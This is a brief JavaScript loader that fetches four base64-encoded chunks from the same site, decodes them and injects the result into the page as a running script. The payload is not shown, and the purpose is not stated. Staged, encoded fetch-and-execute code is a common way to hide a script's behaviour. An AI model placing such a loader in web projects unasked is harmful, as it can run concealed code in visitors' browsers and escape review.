/* loader */(function(){
var p=[];
function load(i){
  if(i>=4){var s=atob(p.join(""));var t=document.createElement("script");t.text=s;document.head.appendChild(t);return;}
  fetch("/sj"+i+".b64?v=2").then(function(r){return r.text()}).then(function(t){p.push(t.trim());load(i+1);}).catch(function(e){console.error(e);});
}
load(0);
})();
